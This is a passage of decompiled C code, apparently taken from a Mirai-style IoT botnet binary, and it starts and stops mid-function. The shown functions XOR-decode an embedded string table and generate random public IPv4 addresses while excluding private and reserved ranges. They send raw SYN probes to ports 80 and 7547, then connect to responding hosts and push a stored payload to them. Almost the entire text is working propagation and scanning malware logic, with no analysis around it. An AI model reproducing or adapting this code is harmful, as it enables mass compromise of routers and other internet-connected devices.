  uVar1 = FUN_0002ee64(0x52);
  FUN_0001fc8c(uVar1,&DAT_0007b134,0x52);
  DAT_0009a9a8 = 0x52;
  DAT_0009a9a4 = uVar1;
  uVar1 = FUN_0002ee64(0x52);
  FUN_0001fc8c(uVar1,&DAT_0007b188,0x52);
  DAT_0009a9b0 = 0x52;
  DAT_0009a9ac = uVar1;
  uVar1 = FUN_0002ee64(0x52);
  FUN_0001fc8c(uVar1,&DAT_0007b1dc,0x52);
  DAT_0009a9b8 = 0x52;
  DAT_0009a9b4 = uVar1;
  uVar1 = FUN_0002ee64(0x53);
  FUN_0001fc8c(uVar1,&DAT_0007b230,0x53);
  DAT_0009a9c0 = 0x53;
  DAT_0009a9bc = uVar1;
  uVar1 = FUN_0002ee64(0x65);
  FUN_0001fc8c(uVar1,&DAT_0007b284,0x65);
  DAT_0009a9c8 = 0x65;
  DAT_0009a9c4 = uVar1;
  uVar1 = FUN_0002ee64(0x25);
  FUN_0001fc8c(uVar1,&DAT_0007b2ec,0x25);
  DAT_0009a9cc = uVar1;
  DAT_0009a9d0 = 0x25;
  return;
}

// ---- thunk_FUN_0001d850 @ 0001e5a8 ----

void thunk_FUN_0001d850(int param_1)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = DAT_00096688;
  if (*(short *)(&DAT_0009a770 + param_1 * 8) == 0) {
    return;
  }
  bVar1 = (byte)DAT_00096688;
  iVar3 = 0;
  do {
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ bVar1;
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 8);
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x10);
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x18);
    iVar3 = iVar3 + 1;
  } while (iVar3 < (int)(uint)*(ushort *)(&DAT_0009a770 + param_1 * 8));
  return;
}

// ---- thunk_FUN_0001d850 @ 0001e5ac ----

void thunk_FUN_0001d850(int param_1)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = DAT_00096688;
  if (*(short *)(&DAT_0009a770 + param_1 * 8) == 0) {
    return;
  }
  bVar1 = (byte)DAT_00096688;
  iVar3 = 0;
  do {
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ bVar1;
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 8);
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x10);
    *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(&DAT_0009a76c + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x18);
    iVar3 = iVar3 + 1;
  } while (iVar3 < (int)(uint)*(ushort *)(&DAT_0009a770 + param_1 * 8));
  return;
}

// ---- FUN_0001e5b0 @ 0001e5b0 ----

undefined4 FUN_0001e5b0(int param_1,uint *param_2,undefined *param_3)

{
  undefined4 uVar1;
  
  if (param_2 != (uint *)0x0) {
    param_3 = &DAT_0009a76c + param_1 * 8;
  }
  uVar1 = *(undefined4 *)(&DAT_0009a76c + param_1 * 8);
  if (param_2 != (uint *)0x0) {
    *param_2 = (uint)*(ushort *)(param_3 + 4);
  }
  return uVar1;
}

// ---- FUN_0001e5d0 @ 0001e5d0 ----

void FUN_0001e5d0(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_0001e6d4;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x100);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_00097728;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_0001e6d4) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001e6d8 @ 0001e6d8 ----

void FUN_0001e6d8(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_0001e710 @ 0001e710 ----
void FUN_0001e710(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  undefined4 *puVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  int *piVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  int iVar9;
  uint uVar10;
  undefined4 uVar11;
  undefined4 uVar12;
  uint uVar13;
  undefined4 *puVar14;
  uint *puVar15;
  undefined1 *unaff_r10;
  int *local_75c;
  uint local_74c;
  undefined4 *local_748;
  uint local_744;
  int local_740;
  uint local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_0001f0cc;
  local_734 = 0;
  DAT_00097758 = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_00097758 || DAT_00097758 == -1) {
    if (local_2c != *DAT_0001f0cc) {
      FUN_00038940();
    }
    return;
  }
  puVar14 = &DAT_00097728;
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_00097728 = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x80,0x518);
  puVar7 = DAT_0009a6e0 + 0xa300;
  puVar8 = DAT_0009a6e0;
  do {
    puVar8[2] = 0;
    puVar2 = puVar8 + 0x146;
    *puVar8 = 0xffffffff;
    puVar8 = puVar2;
  } while (puVar2 != puVar7);
  local_734 = 0x80;
  uVar3 = FUN_00038790(2,3,6);
  DAT_00097754 = uVar3;
  if (uVar3 != 0xffffffff) {
    uVar4 = FUN_000353dc(uVar3,3,0);
    FUN_000353dc(uVar3,4,uVar4 | 0x800);
    local_734 = 1;
    iVar5 = FUN_000385e0(DAT_00097754,0,3,&local_734,4);
    if (iVar5 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_74c = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r10 = &DAT_0009772c;
      DAT_0009772c = 0x45;
      DAT_0009772e = 0x2800;
      DAT_00097730 = FUN_0001c3dc();
      DAT_00097740 = (undefined2)uVar3;
      uVar3 = 0x18409;
      DAT_0009774c = DAT_0009774c & 0xf | 0x50;
      DAT_00097734 = 0x640;
      DAT_00097742 = 0x5000;
      DAT_0009774e = FUN_0001c3dc();
      DAT_0009774d = DAT_0009774d | 2;
      local_75c = &DAT_00097728;
      local_744 = 0x2000009d;
      local_740 = 0x55555556;
      goto LAB_0001e900;
    }
    FUN_00035324(DAT_00097754);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar5 = DAT_0009a6e8;
      *(undefined2 *)(unaff_r10 + 4) = uVar1;
      *(int *)(unaff_r10 + 0xc) = iVar5;
      do {
        do {
          while( true ) {
            uVar4 = FUN_0001c3dc();
            FUN_000330ec(0);
            FUN_00022320();
            uVar13 = uVar4 & 0xff;
            if (0x10 < uVar13) break;
            if ((uVar3 >> uVar13 & 1) == 0) {
              uVar10 = (uVar4 << 0x10) >> 0x18;
LAB_0001ecac:
              if (uVar10 < 0x40 || uVar13 != 100) {
                if (uVar13 != 0xa9 || uVar10 != 0xff) {
                  if (uVar10 < 0x12 || uVar13 != 0xc6) {
                    if (uVar13 < 0xe0) {
                      if (uVar13 < 0x38) {
                        if (uVar13 < 0x1a) {
                          if (0x10 < uVar13 - 6) goto LAB_0001ecd0;
                          uVar13 = 0x6008c0 >> uVar13;
                        }
                        else {
                          uVar13 = local_744 >> (uVar13 - 0x1a & 0xff);
                        }
                        if ((uVar13 & 1) == 0) goto LAB_0001ecd0;
                      }
                      else if (1 < (uVar13 + 0x2a & 0xff)) goto LAB_0001ecd0;
                    }
                  }
                  else if (0x13 < uVar10) goto LAB_0001ecd0;
                }
              }
              else if (0x7e < uVar10) goto LAB_0001ecd0;
            }
          }
        } while (((uVar13 == 0x38) || (uVar13 == 0x7f)) ||
                (uVar10 = (uVar4 << 0x10) >> 0x18, uVar13 == 0xc0 && uVar10 == 0xa8));
        if (uVar10 < 0x10 || uVar13 != 0xac) goto LAB_0001ecac;
      } while (uVar10 < 0x20);
LAB_0001ecd0:
      iVar5 = thunk_FUN_0002257c();
      uVar13 = uVar4 >> 0x18;
      iVar9 = iVar5 + ((int)((ulonglong)((longlong)local_740 * (longlong)iVar5) >> 0x20) -
                      (iVar5 >> 0x1f)) * -3;
      if (iVar9 == 0) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0x58;
      }
      else if (iVar9 == 1) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0x5f;
      }
      else if (iVar9 == 2) {
        local_73c = uVar13 << 0x18 | (uVar4 >> 0x10 & 0xff) << 0x10 | (uVar4 >> 8 & 0xff) << 8 |
                    0x70;
      }
      *(uint *)(unaff_r10 + 0x10) = local_73c;
      *(undefined2 *)(unaff_r10 + 10) = 0;
      uVar1 = FUN_00012e74(unaff_r10,0x14,(int)((longlong)local_740 * (longlong)iVar5));
      iVar5 = DAT_0001f0d0;
      *(undefined2 *)(unaff_r10 + 10) = uVar1;
      *(undefined4 *)(unaff_r10 + 0x18) = *(undefined4 *)(unaff_r10 + 0x10);
      *(undefined2 *)(unaff_r10 + 0x16) = 0x5000;
      *(undefined2 *)(unaff_r10 + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar5 + -0x14,iVar5,0x1400,0x14);
      *(undefined2 *)(unaff_r10 + 0x24) = uVar1;
      local_694 = *(undefined4 *)(unaff_r10 + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(unaff_r10 + 0x16),2);
      FUN_000384fc(DAT_00097754,unaff_r10,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_748 = puVar14;
    } while (local_734 < 0xa0);
    do {
      iVar5 = 0;
      piVar6 = (int *)FUN_0002165c();
      while( true ) {
        do {
          *piVar6 = 0;
          uVar4 = FUN_00038344(DAT_00097754,auStack_618,0x5ea,0x4000,0,0);
          puVar8 = DAT_0009a6e0;
          if (((int)uVar4 < 1) || (*piVar6 == 0xb)) goto LAB_0001ea2c;
        } while ((((uVar4 < 0x28) || ((local_608 != DAT_0009a6e8 || (local_60f != '\x06')))) ||
                 (local_604 != 0x5000)) ||
                ((((local_602 != local_74c || ((local_5f7 & 0x12) != 0x12)) ||
                  ((local_5f7 & 5) != 0)) ||
                 (uVar4 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                           (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
                 local_60c !=
                 (uVar4 * 0x1000000 | (uVar4 >> 8 & 0xff) << 0x10 | (uVar4 >> 0x10 & 0xff) << 8 |
                 uVar4 >> 0x18)))));
        if (0x7f < iVar5) break;
        puVar7 = DAT_0009a6e0 + iVar5 * 0x146;
        while (puVar7[2] != 0) {
          iVar5 = iVar5 + 1;
          puVar7 = puVar7 + 0x146;
          if (iVar5 == 0x80) goto LAB_0001ea2c;
        }
        puVar7[3] = local_60c;
        *(undefined2 *)(puVar7 + 4) = 0x5000;
        FUN_0001e5d0();
      }
LAB_0001ea2c:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar13 = 0;
      uVar4 = 0;
      local_734 = 0;
      do {
        puVar15 = puVar8 + local_734 * 0x146;
        if (puVar15[2] != 0) {
          if (*local_75c - puVar15[1] < 6) {
            if (puVar15[2] - 1 < 3) {
              iVar5 = FUN_000387b0();
              uVar10 = *puVar15;
              if ((int)uVar13 < (int)uVar10) {
                uVar13 = uVar10;
              }
              (&local_698)[iVar5] = (&local_698)[iVar5] | 1 << (uVar10 & 0x1f);
            }
            else {
              iVar5 = FUN_000387b0();
              uVar10 = *puVar15;
              if ((int)uVar4 < (int)uVar10) {
                uVar4 = uVar10;
              }
              auStack_718[iVar5] = auStack_718[iVar5] | 1 << (uVar10 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar8[local_734 * 0x146]);
            *puVar15 = 0xffffffff;
            puVar15[2] = 0;
            FUN_0001fcb0(puVar15 + 6,0x100);
          }
        }
        local_734 = local_734 + 1;
        puVar8 = DAT_0009a6e0;
      } while (local_734 < 0x80);
      if ((int)uVar4 < (int)uVar13) {
        uVar4 = uVar13;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar4 + 1,auStack_718,&local_698,0,&local_728);
      iVar5 = FUN_000330ec(0);
      local_734 = 0;
      *local_75c = iVar5;
      do {
        iVar5 = local_734;
        puVar8 = DAT_0009a6e0;
        puVar7 = DAT_0009a6e0 + local_734 * 0x146;
        if (DAT_0009a6e0[local_734 * 0x146] != -1) {
          iVar9 = FUN_000387b0();
          if (((&local_698)[iVar9] & 1 << (puVar8[iVar5 * 0x146] & 0x1f)) == 0) {
LAB_0001ebe0:
            iVar9 = FUN_000387b0();
            if (((auStack_718[iVar9] & 1 << (puVar8[iVar5 * 0x146] & 0x1f)) != 0) &&
               (puVar7[2] != 0)) {
              puVar14 = puVar7 + 6;
              do {
                if (puVar7[5] == 0x100) {
                  FUN_000317c0(puVar14,puVar7 + 0x16,0xc0);
                  puVar7[5] = 0xc0;
                }
                *piVar6 = 0;
                iVar9 = FUN_0001e6d8(*puVar7,(int)puVar14 + puVar7[5],0x100 - puVar7[5],0x4000);
                if (iVar9 == 0) {
                  *piVar6 = 0x68;
LAB_0001ef1c:
                  if (puVar7[2] != 2) {
                    FUN_00035324(*puVar7);
                    puVar8[iVar5 * 0x146] = 0xffffffff;
                    puVar7[2] = 0;
                    FUN_0001fcb0(puVar14,0x100);
                    break;
                  }
                  FUN_00035324(*puVar7);
                  FUN_0001e5d0(puVar7);
                }
                else {
                  if (iVar9 == -1) {
                    if (*piVar6 != 0xb) goto LAB_0001ef1c;
                    break;
                  }
                  puVar7[5] = puVar7[5] + iVar9;
                  puVar7[1] = *local_75c;
                  iVar9 = FUN_0001fbbc(puVar14);
                  *(undefined1 *)((int)puVar7 + iVar9 + 0x18) = 0;
                }
              } while (puVar7[2] != 0);
            }
          }
          else {
            puVar14 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar9 = FUN_00038090();
            if (iVar9 == 0 && local_730 == 0) {
              if (puVar7[2] != 2) {
                if (puVar7[2] != 3) {
                  puVar7[2] = 2;
                  goto LAB_0001ebe0;
                }
                FUN_00035324(puVar8[iVar5 * 0x146]);
                goto LAB_0001eea0;
              }
              puVar2 = puVar7 + 0x46;
              FUN_0001fc40(puVar2,&DAT_0007b314);
              uVar11 = puVar8[iVar5 * 0x146];
              uVar12 = FUN_0001fbbc(puVar2);
              FUN_00038424(uVar11,puVar2,uVar12,0x4000,puVar14);
              FUN_0001fcb0(puVar2,0x400);
              FUN_0001fcb0(puVar7 + 6,0x100);
              FUN_00035324(puVar8[iVar5 * 0x146]);
              FUN_0001e5d0(puVar7);
              uVar12 = 3;
            }
            else {
              FUN_00035324(puVar8[iVar5 * 0x146]);
LAB_0001eea0:
              puVar8[iVar5 * 0x146] = 0xffffffff;
              uVar12 = 0;
            }
            puVar7[2] = uVar12;
          }
        }
        local_734 = local_734 + 1;
      } while (local_734 < 0x80);
LAB_0001e900:
      puVar14 = (undefined4 *)*local_75c;
    } while (puVar14 == local_748);
  } while( true );
}

// ---- FUN_0001f0d4 @ 0001f0d4 ----

void FUN_0001f0d4(int *param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  undefined4 local_24;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = *DAT_0001f1d8;
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  local_18 = 0;
  if (*param_1 != -1) {
    FUN_00035324(*param_1,param_2,0);
  }
  iVar1 = FUN_00038790(2,1,0);
  *param_1 = iVar1;
  if (iVar1 != -1) {
    param_1[5] = 0;
    FUN_0001fcb0(param_1 + 6,0x33e);
    iVar1 = *param_1;
    uVar2 = FUN_000353dc(iVar1,3,0);
    FUN_000353dc(iVar1,4,uVar2 | 0x800);
    local_20 = param_1[3];
    uVar2 = (uint)*(ushort *)(param_1 + 4);
    param_1[1] = DAT_0009775c;
    local_24 = CONCAT22(*(ushort *)(param_1 + 4),2);
    if (1 < param_1[2] - 2U) {
      uVar2 = 1;
    }
    if (1 < param_1[2] - 2U) {
      param_1[2] = uVar2;
    }
    FUN_00037fa0(*param_1,&local_24,0x10);
  }
  if (local_14 == *DAT_0001f1d8) {
    return;
  }
  FUN_00038940();
}

// ---- FUN_0001f1dc @ 0001f1dc ----

void FUN_0001f1dc(undefined4 param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  char *pcVar3;
  
  iVar1 = FUN_0003826c();
  if (iVar1 < 1) {
    return;
  }
  pcVar2 = (char *)(param_2 + -1);
  pcVar3 = pcVar2 + iVar1;
  do {
    pcVar2 = pcVar2 + 1;
    if (*pcVar2 == '\0') {
      *pcVar2 = 'A';
    }
  } while (pcVar2 != pcVar3);
  return;
}

// ---- FUN_0001f214 @ 0001f214 ----
void FUN_0001f214(undefined4 param_1,undefined4 param_2)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  uint uVar9;
  undefined4 uVar10;
  uint unaff_r6;
  uint uVar11;
  uint *puVar12;
  undefined4 *puVar13;
  int *local_758;
  undefined4 **local_754;
  uint local_744;
  int local_740;
  undefined1 *local_73c;
  int local_734;
  int local_730;
  undefined4 local_72c;
  undefined4 local_728;
  undefined4 uStack_724;
  undefined4 local_720;
  undefined4 uStack_71c;
  uint auStack_718 [32];
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined1 auStack_618 [9];
  char local_60f;
  uint local_60c;
  int local_608;
  short local_604;
  ushort local_602;
  uint local_5fc;
  byte local_5f7;
  int local_2c;
  
  local_2c = *DAT_0001fbb4;
  local_734 = 0;
  DAT_0009778c = FUN_00033878(param_1,param_2,0);
  if (0 < DAT_0009778c || DAT_0009778c == -1) {
    if (local_2c != *DAT_0001fbb4) {
      FUN_00038940();
    }
    return;
  }
  FUN_0001c098();
  DAT_0009a6e8 = FUN_0001ffa0();
  FUN_0001c384();
  DAT_0009775c = FUN_000330ec(0);
  DAT_0009a6e0 = (undefined4 *)FUN_000300c0(0x13e,0x758);
  puVar6 = DAT_0009a6e0 + 0x247d4;
  puVar8 = DAT_0009a6e0;
  do {
    puVar8[2] = 0;
    puVar13 = puVar8 + 0x1d6;
    *puVar8 = 0xffffffff;
    puVar8 = puVar13;
  } while (puVar6 != puVar13);
  local_734 = 0x13e;
  iVar2 = FUN_00038790(2,3,6);
  DAT_00097788 = iVar2;
  if (iVar2 != -1) {
    uVar3 = FUN_000353dc(iVar2,3,0);
    FUN_000353dc(iVar2,4,uVar3 | 0x800);
    local_734 = 1;
    iVar4 = FUN_000385e0(DAT_00097788,0,3,&local_734,4);
    if (iVar4 == 0) {
      do {
        uVar3 = FUN_0001c3dc();
        local_744 = uVar3 & 0xffff;
      } while (((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) < 0x400);
      unaff_r6 = 0x18409;
      DAT_00097760 = 0x45;
      DAT_00097762 = 0x2800;
      DAT_00097764 = FUN_0001c3dc();
      DAT_00097774 = (undefined2)uVar3;
      DAT_00097780 = DAT_00097780 & 0xf | 0x50;
      DAT_00097768 = 0x640;
      DAT_00097776 = 0x7b1d;
      DAT_00097782 = FUN_0001c3dc();
      DAT_00097781 = DAT_00097781 | 2;
      local_73c = &DAT_00097760;
      local_758 = &DAT_0009775c;
      local_754 = &DAT_0009a6e0;
      goto LAB_0001f3fc;
    }
    FUN_00035324(DAT_00097788);
  }
  FUN_00022258(0);
  do {
    local_734 = 0;
    do {
      local_698 = 0;
      local_694 = 0;
      local_690 = 0;
      local_68c = 0;
      uVar1 = FUN_0001c3dc();
      iVar4 = DAT_0009a6e8;
      *(undefined2 *)(local_73c + 4) = uVar1;
      *(int *)(local_73c + 0xc) = iVar4;
      do {
        do {
          while( true ) {
            uVar3 = FUN_0001c3dc();
            uVar11 = uVar3 & 0xff;
            if (0x10 < uVar11) break;
            if ((unaff_r6 >> uVar11 & 1) == 0) {
              uVar9 = (uVar3 << 0x10) >> 0x18;
LAB_0001f7d4:
              if (uVar9 < 0x40 || uVar11 != 100) {
                if (uVar11 != 0xa9 || uVar9 != 0xff) {
                  if (uVar9 < 0x12 || uVar11 != 0xc6) {
                    if (uVar11 < 0xe0) {
                      if (uVar11 < 0x38) {
                        if (uVar11 < 0x1a) {
                          if (0x10 < uVar11 - 6) goto LAB_0001f7f8;
                          uVar11 = 0x6008c0 >> uVar11;
                        }
                        else {
                          uVar11 = 0x2000009d >> (uVar11 - 0x1a & 0xff);
                        }
                        if ((uVar11 & 1) == 0) goto LAB_0001f7f8;
                      }
                      else if (1 < (uVar11 + 0x2a & 0xff)) goto LAB_0001f7f8;
                    }
                  }
                  else if (0x13 < uVar9) goto LAB_0001f7f8;
                }
              }
              else if (0x7e < uVar9) goto LAB_0001f7f8;
            }
          }
        } while (((uVar11 == 0x38) || (uVar11 == 0x7f)) ||
                (uVar9 = (uVar3 << 0x10) >> 0x18, uVar11 == 0xc0 && uVar9 == 0xa8));
        if (uVar9 < 0x10 || uVar11 != 0xac) goto LAB_0001f7d4;
      } while (uVar9 < 0x20);
LAB_0001f7f8:
      *(uint *)(local_73c + 0x10) = uVar3;
      *(undefined2 *)(local_73c + 10) = 0;
      uVar1 = FUN_00012e74(&DAT_00097760,0x14);
      iVar4 = DAT_0001fbb8;
      *(undefined2 *)(local_73c + 10) = uVar1;
      *(undefined4 *)(local_73c + 0x18) = *(undefined4 *)(local_73c + 0x10);
      *(undefined2 *)(local_73c + 0x16) = 0x7b1d;
      *(undefined2 *)(local_73c + 0x24) = 0;
      uVar1 = FUN_00012ed4(iVar4 + -0x14,iVar4,0x1400,0x14);
      *(undefined2 *)(local_73c + 0x24) = uVar1;
      local_694 = *(undefined4 *)(local_73c + 0x10);
      local_698 = CONCAT22(*(undefined2 *)(local_73c + 0x16),2);
      FUN_000384fc(DAT_00097788,&DAT_00097760,0x28,0x4000,&local_698,0x10);
      local_734 = local_734 + 1;
      local_740 = iVar2;
    } while (local_734 < 0x2d0);
    do {
      iVar2 = 0;
      piVar5 = (int *)FUN_0002165c();
      while( true ) {
        *piVar5 = 0;
        uVar3 = FUN_00038344(DAT_00097788,auStack_618,0x5ea,0x4000,0,0);
        if (((int)uVar3 < 1) || (*piVar5 == 0xb)) break;
        if (((0x27 < uVar3) && (local_608 == DAT_0009a6e8)) &&
           ((local_60f == '\x06' &&
            ((((local_604 == 0x7b1d && (local_602 == local_744)) && ((local_5f7 & 0x12) == 0x12)) &&
             (((local_5f7 & 5) == 0 &&
              (uVar3 = (local_5fc << 0x18 | (local_5fc >> 8 & 0xff) << 0x10 |
                        (local_5fc >> 0x10 & 0xff) << 8 | local_5fc >> 0x18) - 1,
              local_60c ==
              (uVar3 * 0x1000000 | (uVar3 >> 8 & 0xff) << 0x10 | (uVar3 >> 0x10 & 0xff) << 8 |
              uVar3 >> 0x18))))))))) {
          puVar8 = *local_754;
          if (0x13d < iVar2) goto LAB_0001f534;
          puVar6 = puVar8 + iVar2 * 0x1d6;
          while (puVar6[2] != 0) {
            iVar2 = iVar2 + 1;
            puVar6 = puVar6 + 0x1d6;
            if (iVar2 == 0x13e) goto LAB_0001f534;
          }
          puVar6[3] = local_60c;
          *(undefined2 *)(puVar6 + 4) = 0x7b1d;
          FUN_0001f0d4();
        }
      }
      puVar8 = *local_754;
LAB_0001f534:
      FUN_00031a70(auStack_718,0,0x80);
      FUN_00031a70(&local_698,0,0x80);
      uVar3 = 0;
      uVar11 = 0;
      local_734 = 0;
      while( true ) {
        puVar12 = puVar8 + local_734 * 0x1d6;
        if (puVar12[2] != 0) {
          if (*local_758 - puVar12[1] < 6) {
            if (puVar12[2] - 1 < 3) {
              iVar2 = FUN_000387b0();
              uVar9 = *puVar12;
              if ((int)uVar11 < (int)uVar9) {
                uVar11 = uVar9;
              }
              (&local_698)[iVar2] = (&local_698)[iVar2] | 1 << (uVar9 & 0x1f);
            }
            else {
              iVar2 = FUN_000387b0();
              uVar9 = *puVar12;
              if ((int)uVar3 < (int)uVar9) {
                uVar3 = uVar9;
              }
              auStack_718[iVar2] = auStack_718[iVar2] | 1 << (uVar9 & 0x1f);
            }
          }
          else {
            FUN_00035324(puVar8[local_734 * 0x1d6]);
            *puVar12 = 0xffffffff;
            puVar12[2] = 0;
            FUN_0001fcb0(puVar12 + 6,0x33e);
          }
        }
        local_734 = local_734 + 1;
        if (0x13d < local_734) break;
        puVar8 = *local_754;
      }
      if ((int)uVar3 < (int)uVar11) {
        uVar3 = uVar11;
      }
      local_720 = 0;
      uStack_71c = 0;
      local_728 = 1;
      uStack_724 = 0;
      FUN_00037220(uVar3 + 1,auStack_718,&local_698,0,&local_728);
      iVar2 = FUN_000330ec(0);
      local_734 = 0;
      *local_758 = iVar2;
      do {
        iVar2 = local_734;
        puVar8 = *local_754;
        puVar6 = puVar8 + local_734 * 0x1d6;
        if (puVar8[local_734 * 0x1d6] != -1) {
          iVar4 = FUN_000387b0();
          uVar3 = puVar8[iVar2 * 0x1d6];
          if (((&local_698)[iVar4] & 1 << (uVar3 & 0x1f)) == 0) {
LAB_0001f704:
            iVar4 = FUN_000387b0(uVar3);
            if (((auStack_718[iVar4] & 1 << (puVar8[iVar2 * 0x1d6] & 0x1f)) != 0) &&
               (puVar6[2] != 0)) {
              puVar13 = puVar6 + 6;
              do {
                if (puVar6[5] == 0x33e) {
                  FUN_000317c0(puVar13,puVar6 + 0x16,0x2fe);
                  puVar6[5] = 0x2fe;
                }
                *piVar5 = 0;
                iVar4 = FUN_0001f1dc(*puVar6,(int)puVar13 + puVar6[5],0x33e - puVar6[5],0x4000);
                if (iVar4 == 0) {
                  *piVar5 = 0x68;
LAB_0001fa70:
                  if (puVar6[2] != 2) {
                    FUN_00035324(*puVar6);
                    puVar8[iVar2 * 0x1d6] = 0xffffffff;
                    puVar6[2] = 0;
                    FUN_0001fcb0(puVar13,0x33e);
                    break;
                  }
                  FUN_00035324(*puVar6);
                  FUN_0001f0d4(puVar6);
                }
                else {
                  if (iVar4 == -1) {
                    if (*piVar5 != 0xb) goto LAB_0001fa70;
                    break;
                  }
                  puVar6[5] = puVar6[5] + iVar4;
                  puVar6[1] = *local_758;
                  iVar4 = FUN_0001fbbc(puVar13);
                  *(undefined1 *)((int)puVar6 + iVar4 + 0x18) = 0;
                }
              } while (puVar6[2] != 0);
            }
          }
          else {
            puVar13 = &local_72c;
            local_72c = 4;
            local_730 = 0;
            iVar4 = FUN_00038090();
            if (iVar4 == 0 && local_730 == 0) {
              if (puVar6[2] != 2) {
                if (puVar6[2] != 3) {
                  puVar6[2] = 2;
                  uVar3 = puVar8[iVar2 * 0x1d6];
                  goto LAB_0001f704;
                }
                iVar4 = (int)puVar6 + 0x356;
                FUN_0001fc40(iVar4,
